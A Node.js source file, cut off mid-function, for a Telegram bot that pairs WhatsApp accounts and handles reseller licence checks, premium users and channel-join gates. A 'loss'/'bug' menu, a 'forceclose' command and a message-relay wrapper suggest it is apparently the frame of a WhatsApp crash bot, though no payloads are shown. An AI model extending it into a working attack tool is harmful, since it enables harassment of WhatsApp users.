const { Telegraf } = require('telegraf');
const config = require('./config');
const ownerID = config.OWNER_IDS[0]; 
const { exec, spawn } = require('child_process');
const { pipeline } = require('stream/promises');
const { createWriteStream } = require('fs');
const fs = require('fs');
const pino = require("pino");
const path = require('path');
const vm = require('vm');
const os = require('os');
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const FormData = require("form-data");
const https = require("https");
const dns = require("dns").promises;
const { URL } = require("url");
const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  generateWAMessageFromContent,
  prepareWAMessageMedia,
  downloadContentFromMessage,
  generateForwardMessageContent,
  generateWAMessage,
  jidDecode,
  areJidsSameUser,
  BufferJSON,
  DisconnectReason,
  proto,
} = require('@whiskeysockets/baileys');
const P = require('pino');
const crypto = require('crypto');
const chalk = require('chalk');
const axios = require('axios');
const moment = require('moment-timezone');
const EventEmitter = require('events');

// ====================== CONFIG ======================
let BOT_TOKEN, OWNER_IDS;
try {
  const cfg = require("./config.js");
  BOT_TOKEN = cfg.BOT_TOKEN;
  OWNER_IDS = cfg.OWNER_IDS;
} catch (e) {
  console.log(chalk.red("❌ config.js file not found!"));
  process.exit(1);
}

// ==================== JSON HELPER FUNCTIONS ====================
const loadJSON = (filePath) => {
  try {
    return JSON.parse(fs.readFileSync(filePath, "utf-8"));
  } catch (err) {
    return [];
  }
};

const saveJSON = (filePath, data) => {
  fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
};

// ==================== AUTO CREATE FOLDER & FILE ====================
const DbDir = "./database";
const sessionPath = "./session";
if (!fs.existsSync(DbDir)) fs.mkdirSync(DbDir, { recursive: true });

const adminFile = "./database/admins.json";

if (!fs.existsSync(adminFile)) {
  fs.writeFileSync(adminFile, "[]");
}

// ==================== LOAD DATA ====================
let adminUsers = loadJSON(adminFile);

const checkAdminUser = (userId) => {
    return adminUsers.map(id => id.toString()).includes(userId.toString());
};

// ====================== MIDDLEWARE ======================
const checkOwner = (ctx, next) => {
  if (!OWNER_IDS.includes(ctx.from.id.toString()))
    return ctx.reply("❗Sorry, This Feature Is Only For Owner");
  return next();
};
const checkAdmin = (ctx, next) => {
  const userId = ctx.from.id.toString();
  
  // Changed owner check from .includes() to direct string comparison
  const isOwner = ownerID && ownerID.toString() === userId;
  const isAdmin = adminUsers && adminUsers.map(id => id.toString()).includes(userId);

  if (!isAdmin && !isOwner) {
    return ctx.reply("❗ Sorry, This Feature Is Only For Admin.");
  }
  return next();
};
// ====================== WHATSAPP SESSION ======================
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = "";
let sock = null;
let lastPairingMessage = null; 
// ====================== RANDOM IMAGE ======================
const randomImages = ["https://files.catbox.moe/5f4vxu.png"];
const getRandomImage = () => randomImages[Math.floor(Math.random() * randomImages.length)];

// Token Configuration & Directory
const TOKEN_VALIDATION_URL = "https://db-losanggels-v2.riskiardiansyh99.chatgpt.site/api/validate-token";
const TOKEN_VALIDATION_TIMEOUT_MS = 10_000;
const TOKEN_RECHECK_INTERVAL_MS = 4 * 60 * 1000;
let tokenValidated = false;

const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./database/active_sessions.json";
const sessions = new Map();

const bot = new Telegraf(BOT_TOKEN);

//============( BANNER START BOT ) =======\\
function startBot() {
  console.clear();
  console.log(chalk.bold.blue(`
███╗   ██╗ ███████╗ ██╗    ██╗
████╗  ██║ ██╔════╝ ██║    ██║
██╔██╗ ██║ █████╗   ██║ █╗ ██║
██║╚██╗██║ ██╔══╝   ██║███╗██║
██║ ╚████║ ███████╗ ╚███╔███╔╝
╚═╝  ╚═══╝ ╚══════╝  ╚══╝╚══╝`.trim()));

  console.log(chalk.bold.blue(`
███████╗ ██████╗   █████╗ 
██╔════╝ ██╔══██╗ ██╔══██╗
█████╗   ██████╔╝ ███████║
██╔══╝   ██╔══██╗ ██╔══██║
███████╗ ██║  ██║ ██║  ██║
╚══════╝ ╚═╝  ╚═╝ ╚═╝  ╚═╝`.trim()));

  console.log(chalk.bold.blue(`
██╗       ██████╗  ███████╗
██║      ██╔═══██╗ ██╔════╝
██║      ██║   ██║ ███████╗
██║      ██║   ██║ ╚════██║
███████╗ ╚██████╔╝ ███████║
╚══════╝  ╚═════╝  ╚══════╝`.trim()));

  console.log(chalk.bold.blue(`
═════════════════════════
𝗗𝗲𝘃𝗲𝗹𝗼𝗽𝗲𝗿 : @makluyt1m
𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 : @makloenggles
`));
}

startBot();

//============( SAFE SOCK & NO SELFSYNC ) =======\\
function createSafeSock(activeSock) {
  let sendCount = 0;
  const MAX_SENDS = 500;
  const normalize = j =>
    j && j.includes("@")
      ? j
      : j.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

  return {
    sendMessage: async (target, message, options = {}) => {
      if (sendCount++ > MAX_SENDS) throw new Error("RateLimit");
      const jid = normalize(target);
      // Applying noSelfSync feature from PouCode Baileys
      const mergedOptions = { noSelfSync: true, ...options };
      return await activeSock.sendMessage(jid, message, mergedOptions);
    },
    relayMessage: async (target, messageObj, opts = {}) => {
      if (sendCount++ > MAX_SENDS) throw new Error("RateLimit");
      const jid = normalize(target);
      return await activeSock.relayMessage(jid, messageObj, opts);
    }
  };
}

//============( SECURITY & TOKEN VALIDATION ) =======\\
const fatalTokenValidation = (reason) => {
  tokenValidated = false;
  console.error(chalk.redBright.bold(`\n[ Token not available (Token invalid or expired) ]`));
  console.error(chalk.red(`Reason: ${reason}`));
  console.error(chalk.red("Bot process stopped.\n"));
  process.exit(1);
};

const verifyValidationSignature = (publicKeyBase64, payload, signatureBase64) => {
  try {
    const publicKey = crypto.createPublicKey({
      key: Buffer.from(publicKeyBase64, "base64"),
      format: "der",
      type: "spki",
    });
    return crypto.verify(
      "sha256",
      Buffer.from(payload, "utf8"),
      { key: publicKey, dsaEncoding: "ieee-p1363" },
      Buffer.from(signatureBase64, "base64"),
    );
  } catch {
    return false;
  }
};

const validateBotToken = async () => {
  if (typeof BOT_TOKEN !== "string" || !/^\d{6,12}:[A-Za-z0-9_-]{30,}$/.test(BOT_TOKEN.trim())) {
    fatalTokenValidation("BOT_TOKEN format is invalid.");
  }
  const tokenHash = crypto.createHash("sha256").update(BOT_TOKEN.trim(), "utf8").digest("hex");
  const nonce = crypto.randomBytes(24).toString("base64url");

  try {
    const [keyResponse, validationResponse] = await Promise.all([
      axios.get(TOKEN_VALIDATION_URL, { timeout: TOKEN_VALIDATION_TIMEOUT_MS, headers: { accept: "application/json" } }),
      axios.post(TOKEN_VALIDATION_URL, { tokenHash, nonce }, { timeout: TOKEN_VALIDATION_TIMEOUT_MS, headers: { "content-type": "application/json", accept: "application/json" } }),
    ]);

    const publicKey = keyResponse?.data?.publicKey;
    const { valid, payload, signature, algorithm } = validationResponse?.data || {};
    if (!valid || algorithm !== "ECDSA_P256_SHA256" || !payload || !signature || !publicKey) {
      fatalTokenValidation("Token not available, please contact reseller");
    }
    if (!verifyValidationSignature(publicKey, payload, signature)) {
      fatalTokenValidation("Token not available, please contact reseller");
    }
    tokenValidated = true;
    return true;
  } catch (error) {
    fatalTokenValidation("Token not available, please contact reseller");
  }
};

const keepTokenValidationAlive = () => {
  setInterval(async () => {
    try { await validateBotToken(); } catch (e) {}
  }, TOKEN_RECHECK_INTERVAL_MS).unref?.();
};

//============( STORE & SESSIONS ) =======\\
const makeInMemoryStore = ({ logger = console } = {}) => {
  const ev = new EventEmitter();
  let chats = {}, messages = {}, contacts = {};
  ev.on('messages.upsert', ({ messages: newMessages }) => {
    for (const msg of newMessages) {
      const chatId = msg.key.remoteJid;
      if (!messages[chatId]) messages[chatId] = [];
      messages[chatId].push(msg);
      if (messages[chatId].length > 100) messages[chatId].shift();
    }
  });
  return {
    chats, messages, contacts,
    bind: (evTarget) => {
      evTarget.on('messages.upsert', (m) => ev.emit('messages.upsert', m));
    }
  };
};

const store = makeInMemoryStore();

function saveActiveSessions(botNumber) {
  try {
    const activeList = [];
    if (!fs.existsSync("./database")) fs.mkdirSync("./database", { recursive: true });
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        activeList.push(...existing, botNumber);
      } else {
        return;
      }
    } else {
      activeList.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(activeList));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

//============( WHATSAPP CONNECTIONS ) =======\\
async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`Found ${activeNumbers.length} active WhatsApp sessions`);

      for (const botNumber of activeNumbers) {
        console.log(`Trying to connect WhatsApp: ${botNumber}`);
        const sessionDir = createSessionDir(botNumber);
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
        const { version } = await fetchLatestBaileysVersion();

        sock = makeWASocket({
          version,
          auth: state,
          printQRInTerminal: false,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
        });

        store.bind(sock.ev);

        await new Promise((resolve) => {
          sock.ev.on("connection.update", async (update) => {
            const { connection, lastDisconnect } = update;
            if (connection === "open") {
              console.log(`Bot ${botNumber} connected!`);
              sessions.set(botNumber, sock);
              resolve();
            } else if (connection === "close") {
              const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
              if (shouldReconnect) {
                initializeWhatsAppConnections();
              } else {
                resolve();
              }
            }
          });
          sock.ev.on("creds.update", saveCreds);
        });
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error);
  }
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot.sendMessage(
    chatId,
    `\`\`\`◇ ᴘʀᴏsᴇs ᴘᴀɪʀɪɴɢ ɴᴏᴍᴏʀ ᴀɴᴅᴀ :  ${botNumber}.....\`\`\``,
    { parse_mode: "Markdown" }
  ).then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  sock = makeWASocket({
    version,
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  store.bind(sock.ev);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await connectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(`\`\`\`◇ ꜰᴀɪʟᴇᴅ ᴘᴀɪʀɪɴɢ\`\`\``, {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }).catch(() => {});
        try { fs.rmSync(sessionDir, { recursive: true, force: true }); } catch (e) {}
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(`\`\`\`◇ ᴘᴀɪʀɪɴɢ sᴜᴄᴄᴇs ɴᴏᴍᴏʀ ʙᴏᴛ ᴀɴᴅᴀ ${botNumber}\`\`\``, {
        chat_id: chatId,
        message_id: statusMessage,
        parse_mode: "Markdown",
      }).catch(() => {});
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber);
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
          await bot.editMessageText(`\`\`\`◇ ᴘₐɪʀɪɴɢ ʙᴏᴛ ᴀɴᴅᴀ ⬇ \`\`\`\nʏᴏᴜʀ ᴄᴏᴅᴇ : ${formattedCode}`, {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }).catch(() => {});
        }
      } catch (error) {
        console.error("Error requesting pairing code:", error);
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);
  return sock;
}

//============( MAIN APP LAUNCHER ) =======\\
function startBotHeader() {
  console.log(chalk.bold.cyan("============================================="));
  console.log(chalk.bold.blue("         LOS ENGGELS SYSTEM INITIALIZED      "));
  console.log(chalk.bold.cyan("============================================="));
}

async function startApp() {
  startBotHeader(); // Now safe because the function is defined above
  console.log(chalk.bold.blue("Checking and validating bot database token..."));
  await validateBotToken();
  keepTokenValidationAlive();

  await initializeWhatsAppConnections();
  
}
startApp().catch((err) => {
  console.error("Fatal Error:", err);
  process.exit(1);
});

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));

// ====================== BLINK BUTTON SYSTEM ======================
const blinkIntervals = new Map();

const BLINK_FRAMES = [
  [
    [{ text: "ᴀʟʟ ᴍᴇɴᴜ", callback_data: "all_menu", style: "primary", icon_custom_emoji_id: "5316977664848837418" }],
    [
      { text: "ʟᴏss ᴍᴇɴᴜ", callback_data: "bug_menu", style: "primary", icon_custom_emoji_id: "6044182530767196926" },
      { text: "ᴏᴡɴᴇʀ ᴍᴇɴᴜ", callback_data: "owner_menu_1", style: "primary", icon_custom_emoji_id: "5352670019899652428" }
    ],
    [
      { text: "ᴄʜᴀɴɴᴇʟ ᴏғғɪᴄɪᴀʟ", url: "https://t.me/rizobugvnew", style: "primary", icon_custom_emoji_id: "5316826301611390284" },
      { text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizobugvnew", style: "primary", icon_custom_emoji_id: "5319301933645707826" }
    ]
  ],
  [
    [{ text: "ᴀʟʟ ᴍᴇɴᴜ", callback_data: "all_menu", style: "primary", icon_custom_emoji_id: "5316977664848837418" }],
    [
      { text: "ʟᴏss ᴍᴇɴᴜ", callback_data: "bug_menu", style: "primary", icon_custom_emoji_id: "6044182530767196926" },
      { text: "ᴏᴡɴᴇʀ ᴍᴇɴᴜ", callback_data: "owner_menu", style: "primary", icon_custom_emoji_id: "5352670019899652428" }
    ],
    [
      { text: "ᴄʜᴀɴɴᴇʟ ᴏғғɪᴄɪᴀʟ", url: "https://t.me/rizobugvnew", style: "primary", icon_custom_emoji_id: "5316826301611390284" },
      { text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizobugvnew", style: "primary", icon_custom_emoji_id: "5319301933645707826" }
    ]
  ]
];

function stopBlink(chatId) {
  const key = String(chatId);
  if (blinkIntervals.has(key)) {
    clearInterval(blinkIntervals.get(key));
    blinkIntervals.delete(key);
  }
}

function startBlink(ctx, messageId) {
  const key = String(ctx.chat.id);
  stopBlink(key);

  let frame = 0;
  const interval = setInterval(async () => {
    frame = (frame + 1) % BLINK_FRAMES.length;
    try {
      await ctx.telegram.editMessageReplyMarkup(
        ctx.chat.id,
        messageId,
        null,
        { inline_keyboard: BLINK_FRAMES[frame] }
      );
    } catch (e) {
      if (!String(e.message).includes("not modified")) {
        stopBlink(key);
      }
    }
  }, 1500);

  blinkIntervals.set(key, interval);
}

// Auto-stop blinking when user clicks any button
bot.on("callback_query", async (ctx, next) => {
  stopBlink(ctx.chat.id);
  return next();
});

// ==========================================
// MANDATORY JOIN CHANNEL DATABASE MANAGEMENT
// ==========================================
const CHANNELS_FILE = 'channels.json';

const getChannels = () => {
    if (!fs.existsSync(CHANNELS_FILE)) {
        const defaultChannels = []; 
        fs.writeFileSync(CHANNELS_FILE, JSON.stringify(defaultChannels, null, 2));
        return defaultChannels;
    }
    try {
        const channels = JSON.parse(fs.readFileSync(CHANNELS_FILE, 'utf8'));
        return Array.isArray(channels) ? channels : [];
    } catch (e) {
        return []; 
    }
};

const saveChannels = (channels) => {
    fs.writeFileSync(CHANNELS_FILE, JSON.stringify(channels, null, 2));
};

// ==========================================
// ANTI CULIK BOT DATABASE MANAGEMENT
// ==========================================
const anticulikFile = './database/anticulik.json';

const getAntiCulikStatus = () => {
    if (!fs.existsSync(anticulikFile)) {
        if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
        fs.writeFileSync(anticulikFile, JSON.stringify({ active: false }, null, 2));
        return false;
    }
    try {
        const data = JSON.parse(fs.readFileSync(anticulikFile, 'utf8'));
        return typeof data.active === 'boolean' ? data.active : false;
    } catch (e) {
        return false;
    }
};

const setAntiCulikStatus = (status) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(anticulikFile, JSON.stringify({ active: status }, null, 2));
};

// blockcmd database management
const dbFile = './database/blocked_commands.json';

// Load blocked command list from JSON file when bot starts
let blockedCommands = [];
if (fs.existsSync(dbFile)) {
    try {
        blockedCommands = JSON.parse(fs.readFileSync(dbFile, 'utf8'));
    } catch (e) {
        blockedCommands = [];
    }
}

// Helper function to save permanent changes to JSON file
function saveBlockedCommands() {
    fs.writeFileSync(dbFile, JSON.stringify(blockedCommands, null, 2));
}

// ==========================================
// BLOCK CMD CHECKER MIDDLEWARE 
// ==========================================
const checkBlockedCmd = async (ctx, next) => {
    if (typeof secureMode !== 'undefined' && secureMode) return next();
    const text = ctx.message?.text || "";
    if (!text.startsWith("/")) return next();
    
    // Extract command name from message (e.g. "/forceclose" becomes "forceclose")
    const commandName = text.split(" ")[0].replace("@" + ctx.botInfo?.username, "").replace("/", "").toLowerCase();

    if (blockedCommands.includes(commandName)) {
        return ctx.reply(`❌ Command /${commandName} is currently disabled/blocked by Owner.`);
    }
    return next();
};

// Attach block command middleware so it runs automatically on every message
bot.use(checkBlockedCmd);


// ==========================================
// ANTI-CULIK EVENT LISTENER 
// ==========================================
bot.on('my_chat_member', async (ctx) => {
    try {
        const isAntiCulikActive = typeof getAntiCulikStatus === 'function' ? getAntiCulikStatus() : true;
        if (!isAntiCulikActive) return; // If disabled, bot can freely enter groups

        if (ctx.chat && (ctx.chat.type === 'group' || ctx.chat.type === 'supergroup')) {
            const groupId = ctx.chat.id;
            const groupName = ctx.chat.title || 'No Name';
            
            const updateChatMember = ctx.update.my_chat_member;
            const newChatMember = updateChatMember ? updateChatMember.new_chat_member : null;
            const status = newChatMember ? newChatMember.status : null;

            if (status === 'member' || status === 'administrator') {
                const inviter = updateChatMember.from;
                const inviterName = inviter ? `${inviter.first_name} (@${inviter.username || 'none'})` : 'Unknown';

                // 1. Send insult message to group first (safe, wrapped in try-catch)
                await ctx.telegram.sendMessage(
                    groupId, 
                    "idiot stealing² bot bought sc dumb"
                ).catch(() => {});

                // 2. Bot immediately leaves group
                await ctx.telegram.leaveChat(groupId).catch(() => {});

                // 3. Send report to Owner in private chat
                if (typeof ownerID !== 'undefined') {
                    await ctx.telegram.sendMessage(
                        ownerID, 
                        `🚨 *SOMEONE STOLE YOUR BOT* 🚨\n\n` +
                        `Bot was just stolen to a group and *immediately auto-left*:\n` +
                        `📌 *Group Name:* ${groupName}\n` +
                        `🆔 *Group ID:* \`${groupId}\`\n` +
                        `👤 *Thief:* ${inviterName}\n\n` +
                        `_(Disable anti-culik feature if you want to manually add bot to this group)_`,
                        { parse_mode: 'Markdown' }
                    ).catch(err => console.error("Failed to send message to owner:", err));
                }
                
                return;
            }
        }
    } catch (e) {
        // Prevent total bot crash
    }
});

// ==========================================
// MANDATORY JOIN CHANNEL MIDDLEWARE
// ==========================================
const checkSubscription = async (ctx, next) => {
    if (ctx.from && ctx.from.id === ownerID) return next();

    const channels = getChannels();
    if (!channels || channels.length === 0) return next();

    let notJoinedChannels = [];

    for (const channel of channels) {
        try {
            const chatMember = await ctx.telegram.getChatMember(channel, ctx.from.id);
            if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
                notJoinedChannels.push(channel);
            }
        } catch (e) {
            notJoinedChannels.push(channel);
        }
    }

    if (notJoinedChannels.length > 0) {
        const buttons = notJoinedChannels.map(ch => {
            const cleanName = ch.replace('@', '');
            return [{ text: `📢 Join ${ch}`, url: `https://t.me/${cleanName}`, style: 'danger' }];
        });
        
        buttons.push([{ text: '🔄 Check Join Status', callback_data: 'check_sub', style: 'success' }]);

        const msgText = "⚠️ **You must join the following channels first to use the bot!**\n\n" +
                        notJoinedChannels.map(ch => `• ${ch}`).join('\n') +
                        "\n\n_After joining, click the Check Status button below._";

        if (ctx.callbackQuery) {
            return ctx.answerCbQuery("❌ You haven't joined all mandatory channels!", { show_alert: true });
        }

        return ctx.reply(msgText, {
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: buttons }
        });
    }

    return next();
};

// Attach mandatory join channel middleware
bot.use(checkSubscription);

bot.action('check_sub', async (ctx) => {
    const channels = getChannels();
    let notJoined = false;

    for (const channel of channels) {
        try {
            const chatMember = await ctx.telegram.getChatMember(channel, ctx.from.id);
            if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
                notJoined = true;
                break;
            }
        } catch (e) {
            notJoined = true;
            break;
        }
    }

    if (notJoined) {
        return ctx.answerCbQuery("❌ You still haven't joined one of the channels!", { show_alert: true });
    }

    await ctx.answerCbQuery("✅ Thank you for joining!");
    try {
        await ctx.deleteMessage();
    } catch (e) {}
    
    return ctx.reply("🎉 Verification successful, access has been granted!.");
}); 

let secureMode = false;
const usePairingCode = true;

const premiumFile = './database/premium.json';
const cooldownFile = './database/cooldown.json'

const loadPremiumUsers = () => {
    try {
        const data = fs.readFileSync(premiumFile);
        return JSON.parse(data);
    } catch (err) {
        return {};
    }
};

const savePremiumUsers = (users) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(premiumFile, JSON.stringify(users, null, 2));
};

const addPremiumUser = (userId, duration) => {
    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');
    premiumUsers[userId] = expiryDate;
    savePremiumUsers(premiumUsers);
    return expiryDate;
};

const removePremiumUser = (userId) => {
    const premiumUsers = loadPremiumUsers();
    delete premiumUsers[userId];
    savePremiumUsers(premiumUsers);
};

const isPremiumUser = (userId, chatId) => {
    // If sender is Owner, pass immediately
    if (userId == ownerID) return true;

    const premiumUsers = loadPremiumUsers();
    
    // Check if the user or group is in premium database
    const targetId = (chatId && chatId < 0) ? chatId : userId;
    
    if (premiumUsers[targetId] || premiumUsers[userId]) {
        const activeKey = premiumUsers[targetId] ? targetId : userId;
        const expiryDate = moment(premiumUsers[activeKey], 'DD-MM-YYYY');
        
        if (moment().isBefore(expiryDate)) {
            return true;
        } else {
            removePremiumUser(activeKey);
            return false;
        }
    }
    return false;
};

const loadCooldown = () => {
    try {
        const data = fs.readFileSync(cooldownFile)
        return JSON.parse(data).cooldown || 5
    } catch {
        return 5
    }
}

const saveCooldown = (seconds) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(cooldownFile, JSON.stringify({ cooldown: seconds }, null, 2))
}

let cooldown = loadCooldown()
const userCooldowns = new Map()
// ==========================================
// 📢 MANDATORY JOIN CHANNEL MANAGEMENT (BY OWNER)
// ==========================================
bot.command('addchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");
    
    const args = ctx.message.text.split(" ")[1];
    if (!args || !args.startsWith('@')) {
        return ctx.reply("⚠️ Wrong format!\nExample: `/addchannel @channelname`", { parse_mode: 'Markdown' });
    }

    let channels = getChannels();
    if (channels.includes(args)) {
        return ctx.reply(`⚠️ Channel \`${args}\` is already in the mandatory join list!`, { parse_mode: 'Markdown' });
    }

    channels.push(args);
    saveChannels(channels);

    await ctx.reply(`✅ Successfully added \`${args}\` to mandatory join list!\n\n📋 Total channels now: ${channels.length}`, { parse_mode: 'Markdown' });
});

bot.command('delchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");
    
    const args = ctx.message.text.split(" ")[1];
    if (!args) {
        return ctx.reply("⚠️ Wrong format!\nExample: `/delchannel @channelname`", { parse_mode: 'Markdown' });
    }

    let channels = getChannels();
    const index = channels.indexOf(args);
    if (index === -1) {
        return ctx.reply(`❌ Channel \`${args}\` not found in list!`, { parse_mode: 'Markdown' });
    }

    channels.splice(index, 1);
    saveChannels(channels);

    await ctx.reply(`✅ Successfully removed \`${args}\` from mandatory join list!\n\n📋 Total channels remaining: ${channels.length}`, { parse_mode: 'Markdown' });
});

bot.command('listchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");

    let channels = getChannels();
    if (channels.length === 0) {
        return ctx.reply("📋 No mandatory join channels configured yet.");
    }

    let text = `📋 **MANDATORY JOIN CHANNEL LIST**\n\n`;
    channels.forEach((ch, idx) => {
        text += `${idx + 1}. \`${ch}\`\n`;
    });
    text += `\n_Use /addchannel or /delchannel to modify._`;

    await ctx.reply(text, { parse_mode: 'Markdown' });
});

// ==========================================
// 🚨 ANTI-CULIK SETTINGS (ON / OFF)
// ==========================================
bot.command('anticulik', async (ctx) => {
    try {
        if (ctx.from.id.toString() !== ownerID.toString()) {
            return ctx.reply("❌ ☇ Access for owner only");
        }
        
        const args = ctx.message.text.split(' ');
        const currentStatus = getAntiCulikStatus();

        if (args[1] === 'on') {
            setAntiCulikStatus(true);
            await ctx.reply("✅ Anti-Culik feature successfully ACTIVATED.");
        } else if (args[1] === 'off') {
            setAntiCulikStatus(false);
            await ctx.reply("❌ Anti-Culik feature successfully DISABLED.");
        } else {
            return ctx.reply("🪧 ☇ Format: /anticulik on or /anticulik off");
        }
    } catch (e) {
        await ctx.reply("An error occurred while processing anti-culik command.");
    }
});

// ==========================================
// 🛡️ BLOCK / UNBLOCK CMD MANAGEMENT (BY OWNER)
// ==========================================
bot.command("blockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");

    const args = ctx.message.text.split(" ");
    const targetCmd = args[1]?.toLowerCase().replace("/", "");

    if (!targetCmd) {
        return ctx.reply("⚠️ Wrong format!\nExample: `/blockcmd forceclose`", { parse_mode: 'Markdown' });
    }

    if (blockedCommands.includes(targetCmd)) {
        return ctx.reply(`⚠️ Command \`/${targetCmd}\` is already blocked!`, { parse_mode: 'Markdown' });
    }

    blockedCommands.push(targetCmd);
    saveBlockedCommands(); // <--- Save permanently to JSON file
    return ctx.reply(`✅ Successfully blocked command: \`/${targetCmd}\``, { parse_mode: 'Markdown' });
});

bot.command("unblockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");

    const args = ctx.message.text.split(" ");
    const targetCmd = args[1]?.toLowerCase().replace("/", "");

    if (!targetCmd) {
        return ctx.reply("⚠️ Wrong format!\nExample: `/unblockcmd forceclose`", { parse_mode: 'Markdown' });
    }

    const index = blockedCommands.indexOf(targetCmd);
    if (index === -1) {
        return ctx.reply(`❌ Command \`/${targetCmd}\` is not in the blocked list!`, { parse_mode: 'Markdown' });
    }

    blockedCommands.splice(index, 1);
    saveBlockedCommands(); // <--- Update changes to JSON file (takes effect immediately!)
    return ctx.reply(`✅ Successfully unblocked command: \`/${targetCmd}\``, { parse_mode: 'Markdown' });
});

bot.command("listblockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ This command is for Owner only!");

    if (blockedCommands.length === 0) {
        return ctx.reply("📋 Currently no commands are blocked.");
    }

    let text = "📋 **BLOCKED COMMAND LIST**\n\n";
    blockedCommands.forEach((cmd, idx) => {
        text += `${idx + 1}. \`/${cmd}\`\n`;
    });
    text += `\n_Use /unblockcmd to unblock._`;

    return ctx.reply(text, { parse_mode: 'Markdown' });
});

bot.command("setcd", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Access for owner only");
    }

    const args = ctx.message.text.split(" ");
    const seconds = parseInt(args[1]);

    if (isNaN(seconds) || seconds < 0) {
        return ctx.reply("🪧 ☇ Format: /setcd 5");
    }

    cooldown = seconds
    saveCooldown(seconds)
    ctx.reply(`✅ ☇ Cooldown successfully set to ${seconds} seconds`);
});

bot.command("delsesi", checkOwner, async (ctx) => {
  
  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;

    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }

    if (deleted) {
      await ctx.reply("✅ ☇ Session successfully deleted, panel will restart");
      setTimeout(() => {
        process.exit(1);
      }, 2000);
    } else {
      ctx.reply("🪧 ☇ No session folder found");
    }
  } catch (err) {
    console.error(err);
    ctx.reply("❌ ☇ Failed to delete session");
  }
});

// ==========================================
// OWNER / ADMIN CHECK HELPER
// ==========================================
function isOwnerOrAdmin(userId) {
  const sId = userId.toString();
  const isOwner = (sId === ownerID?.toString());
  const isAdmin = adminUsers && adminUsers.map(id => id.toString()).includes(sId);
  return isOwner || isAdmin;
}

bot.command('addprem', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access for Owner or Admin only!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addprem 12345678 30");
    }
    const targetId = args[1];
    const duration = parseInt(args[2]);
    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Duration must be a number in days");
    }
    const expiryDate = addPremiumUser(targetId, duration);
    ctx.reply(`✅ ☇ ${targetId} successfully added as premium user until ${expiryDate}`);
});

bot.command('delprem', async (ctx) => {
    const userId = ctx.from.id;
